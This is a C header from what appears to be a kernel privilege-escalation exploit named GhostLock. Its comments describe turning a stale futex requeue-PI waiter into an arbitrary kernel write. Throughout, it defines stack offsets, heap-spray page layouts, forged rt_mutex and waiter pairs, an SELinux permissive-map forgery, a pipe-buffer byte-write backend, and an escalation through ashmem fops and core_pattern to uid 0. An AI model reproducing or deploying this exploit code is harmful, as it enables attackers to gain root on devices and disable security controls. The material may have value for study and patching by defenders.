/* glstage -- the GhostLock write primitive and the escalation that follows it.
 *
 * The primitive, in one paragraph.  A thread W blocks in
 * FUTEX_WAIT_REQUEUE_PI, so rt_mutex_start_proxy_lock() has put a
 * struct rt_mutex_waiter on W's kernel stack.  Requeueing that waiter while a
 * deadlock cycle exists makes the chain walk return -EDEADLK, and the rollback
 * clears the *requeuer's* pi_blocked_on instead of W's -- W keeps a stale
 * pointer to its own stack slot.  W then makes exactly one more syscall: an
 * ioctl on /dev/hwlog_exception whose 1288-byte copy_from_user lands on that
 * slot, so every field of the waiter is now attacker chosen.  Finally another
 * thread calls sched_setattr(W), which re-enters
 * rt_mutex_adjust_prio_chain(), dequeues the forged waiter and lets
 * rb_erase_cached() perform *(waiter->rb_left) = waiter->__rb_parent_color.
 *
 * All the offsets in here are measured from this build's vmlinux; see
 * notes/MILESTONE-RECLAIM-PROVEN.md and scripts/measure-carriers.py.
 */
#ifndef GL_STAGE_H
#define GL_STAGE_H

#include <sched.h>
#include <stddef.h>
#include <stdint.h>

/* Offset inside the 1288-byte erecovery payload at which rt_waiter begins:
 *   SyS_ioctl(0x40) + do_vfs_ioctl(0x90) + erecovery_ioctl(0x10)
 *   + erecovery_write_event_user(0x540) - buffer@sp+0x30  ->  E-0x5f0
 *   rt_waiter = SyS_futex(0x80) + do_futex(0x120) + fwrp(0x1c0) - waiter@sp+0x90
 *             = E-0x2d0
 *   offset = 0x5f0 - 0x2d0 = 0x320
 */
#ifndef GL_WAITER_OFF
#define GL_WAITER_OFF 0x380u
#endif
#ifndef GL_CARRIER_LEN
#define GL_CARRIER_LEN 0x508u
#endif

/* Layout inside the sprayed 8160-byte xattr value.  The value starts at
 * S + 0x20 because tmpfs allocates struct simple_xattr + size. */
/* Payload offset inside the reclaimed block.  setxattr stores a struct
 * simple_xattr header first (0x20), an AF_UNIX skb data area does not. */
#ifndef GL_HDR
#define GL_HDR 0x20u
#endif
#define GL_LOCK_OFF 0x040u /* -> S+0x060 */
#define GL_W_OFF 0x0C0u    /* -> S+0x0E0 */
#define GL_FOPS_OFF 0x200u /* -> S+0x220 */

/* Each *(target) = value needs its own (fake lock, fake top waiter) pair,
 * because the walk dequeues the waiter and clears its rb node.  Three writes
 * (read mm->owner, then cred and real_cred) therefore need three pairs. */
/* Which pair's fake lock->owner points at the in-page fake task.  The walk must
 * take the owner branch for rt_mutex_setprio() to write &rt_sched_class into
 * FT+0x150 -- that write IS the slide capture.  The pair used by the capture
 * probe write therefore has to carry owner=FT; ghostlock.c's GL_PAIR_PROBE is
 * 10, keep the two in sync (a mismatch silently breaks the capture:
 * FT.sched_class stays at its sent value => SLIDE 2MB_aligned=0). */
#ifndef GL_CAPTURE_PAIR
#define GL_CAPTURE_PAIR 10
#endif

#define GL_PAIR_BASE 0x400u	/* payload offset of pair 0 */
#define GL_PAIR_STRIDE 0x100u	/* lock at +0x00, waiter at +0x80 */
/* Carrier selection.  Default: the erecovery ioctl's 1288-byte copy
 * (work/diag/GEOMETRY-DEVICE-2026-12-14.md).  GL_CARRIER_MCAST instead uses
 * setsockopt(IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, payload, 0x108): on the
 * DEVICE that branch copies 264 bytes at depth D_c=0x248, so
 * GL_WAITER_OFF=0x58 and GL_CARRIER_LEN=0x108
 * (work/diag/E-CARRIER-CANDIDATES.md).  The QEMU build's depth is 0x220,
 * shallower than its waiter (0x2d0), so the mcast carrier only works on the
 * device; QEMU keeps the erecovery carrier. */
#define GL_PAIR_COUNT 11

/* ---- A2: forged policydb.permissive_map node (GL_CHAIN_ROUTE_A_PERMISSIVE) --
 * The node lives at S + GL_PERM_NODE_OFF (64B: next@0, maps[6]@8..55,
 * startbit@56); the second write's value points at S + GL_PERM_VALUE_OFF, whose
 * +8/+16 the rb_erase collateral store touches.  Both must stay inside free
 * template space: outside the pair area (0x160 .. 0x160+GL_PAIR_COUNT*0x80) and
 * outside the PRV / bootid-restore area (S+0x700 .. S+0x720) -- enforced by the
 * static asserts in r6_compact_tpl_init().
 * GL_PERM_STARTBIT/GL_PERM_MAPS1 pick the permissive window: maps[1] covers
 * types startbit+64 .. startbit+127.  maps[0] is NOT usable -- W1's collateral
 * store overwrites it with &policydb.permissive_map.node. */
#ifndef GL_PERM_NODE_OFF
#define GL_PERM_NODE_OFF 0x800u
#endif
#ifndef GL_PERM_VALUE_OFF
#define GL_PERM_VALUE_OFF 0x880u
#endif
#ifndef GL_PERM_STARTBIT
#define GL_PERM_STARTBIT 1098u	/* shell(1162) -> maps[1] bit 0 */
#endif
#ifndef GL_PERM_MAPS1
#define GL_PERM_MAPS1 0xFFFFFFFFFFFFFFFFull
#endif

struct gl_page {
	uint64_t base; /* S + GL_HDR: address of payload[0] */
	uint64_t lock;
	uint64_t waiter;
	uint64_t fops;
	uint64_t task;
	uint64_t locks[GL_PAIR_COUNT];
	uint64_t waiters[GL_PAIR_COUNT];
};

/* ---- byte-granular write backend (route B, pipe_write() merge branch) -----
 * gl_bytezero_init() arms ONE pipe whose pipe->bufs array lives at a known
 * linear address; each gl_bytezero() then redirects one buffer's page to the
 * target page and merges 4 bytes into it.  Every write consumes one fake
 * lock/waiter pair and a pair is single-use (a second walk on a dirty rb_node
 * can spin for ever).  GL_PAIR_COUNT = 11 covers the union of the historical
 * S2/bytezero builds and the S2-free leaf-null build: write1, oracle, the
 * left-null HKIP zero write (pair 1), write2, write3, bytezero, the S2-intact
 * probe, the two S2 placement redirects, the boot_id cleanup and the chain
 * probe.  The S2-free build (GL_HKIP_PID_ZERO_COLLAT) uses only 7 of them:
 * probe 10, write1 0, oracle 6, zero 1, write2 3, write3 4, cleanup 9.
 * Eleven pairs occupy payload 0x400..0xEE0; the donor starts at kernel S+0x1000
 * (payload 0x1000-GL_HDR, i.e. 0xFE0 for the xattr GL_HDR=0x20 build), so 11 is
 * the largest count that still leaves the donor and FT (0x1400) untouched.
 * NOTE (2026-12-14): the S2 buffers are order-2 *page* allocations, not
 * kmalloc-16k slab objects -- this kernel has no kmalloc-16k cache
 * (KMALLOC_SHIFT_HIGH = 13).  Placement is proven by redirect+readback.
 * Never close the pipe or exit: the buffer pages now point at kernel pages and
 * free_pipe_info() would put_page() them. */
int gl_bytezero_init(uint64_t bufs_kva, int pipe_write_fd,
                     unsigned pipe_buffers, int hwlog_fd,
                     const uint64_t *locks, int n_locks, uint64_t fake_task);
/* --carrier-only pre-flight: with this enabled gl_write() stops right after the
 * carrier syscall has run on the waiter thread and returns 1 -- sched_setattr(),
 * the PI walk and the store are skipped entirely.  Without it, gl_write()
 * returns 0 on success (negative on failure). */
void gl_carrier_only(int on);

int gl_bytezero(uint64_t addr, uint32_t value);
int gl_bytezero_remaining(void);
/* Resume accounting after the pipe already holds buffers that were written
 * before arming (N full buffers still queued). */
void gl_bytezero_seed(unsigned nrbufs);

/* Lay the fake rt_mutex, the fake top waiter and the fake file_operations into
 * the spray value.  `unlocked_ioctl` is set to `store_gadget`. */
void gl_build_page(uint8_t *payload, size_t len, uint64_t S,
		   uint64_t store_gadget, uint64_t fake_task,
		   struct gl_page *out);

/* R6 compact 4KB self-referential fake page (T at S+0, 11 pairs at
 * S+0x160+i*0x80, PRV at S+0x700).  Copies the 0xA00-byte template at every
 * 4KB boundary of the 36544-byte stream payload (frag starts at 3776) and at
 * offset 0. */
void gl_build_page_compact(uint8_t *payload, size_t payload_len, uint64_t S,
			   struct gl_page *out);

/* R7: 3776-byte AF_UNIX SOCK_DGRAM template for dma-kmalloc-4k head objects.
 * Places the same 0xA00-byte compact template at offset 0 only; bytes after
 * 0xA00 are zero.  skb_shared_info starts at 0xEC0 (3776), so the template
 * never overlaps kernel skb metadata. */
void gl_build_obj_template(uint8_t *payload, size_t payload_len, uint64_t S,
			   struct gl_page *out);

/* Perform one *(target) = value.  Returns 0 on success (the walk ran), -1 if
 * the futex dance or the carrier did not get far enough. */
int gl_write(uint64_t fake_lock, uint64_t fake_task, uint64_t target,
	     uint64_t value, int hwlog_fd, int verbose);

/* Zero 8 bytes at `addr` through the rb_erase collateral store
 * (parent = addr-8, rb_left = rb_right = NULL -> parent->rb_right = NULL).
 * Requires addr to be canonical and 8-byte aligned.  Returns 0 when the walk
 * ran, -1 otherwise (bad address, futex dance or carrier did not get far). */
int gl_write_zero8(uint64_t fake_lock, uint64_t fake_task, uint64_t addr,
		   int hwlog_fd, int verbose);

/* Result/errno of the most recent carrier syscall (for --carrier-only). */
int gl_last_carrier_rc(void);
int gl_last_carrier_errno(void);

/* R8: cache the original allowed cpuset mask before any runtime CPU pin.
 * gl_write_common selects waiter/park CPUs from this cached mask, never from
 * the current (possibly singleton) main affinity. */
void gl_set_host_cpus(const cpu_set_t *mask);

/* R8: global fail-closed pair-reuse latch.  s1_pair() calls gl_note_pair_reuse()
 * when a fake (lock, waiter) pair is used twice; gl_write_common refuses every
 * subsequent non-carrier-only walk once latched. */
void gl_note_pair_reuse(void);
int gl_pair_reused(void);

#ifdef GL_R9_SUPERVISOR
/* R9: once glstage is entered (or CMP_REQUEUE_PI issued), a process must not
 * take the pre-walk "retry" exit; r9_retry_code() parks instead. */
int gl_glstage_entered(void);
int gl_cmp_started(void);
#endif

/* Everything from "ashmem_misc.fops is now ours" to uid 0. */
int gl_escalate(uint64_t core_pattern, uint64_t store_gadget,
		const char *helper_path, int verbose);

/* The core-dump pipe handler: runs as uid 0, writes the proof file. */
int gl_helper_main(const char *proof);

/* Read /proc/kallsyms for one symbol.  Returns 0 if found. */
int gl_ksym(const char *name, uint64_t *out);

/* Create /dev/ashmem from /proc/misc (needs root; call before dropping). */
int gl_make_ashmem_node(char *path, size_t path_len);

#endif /* GL_STAGE_H */
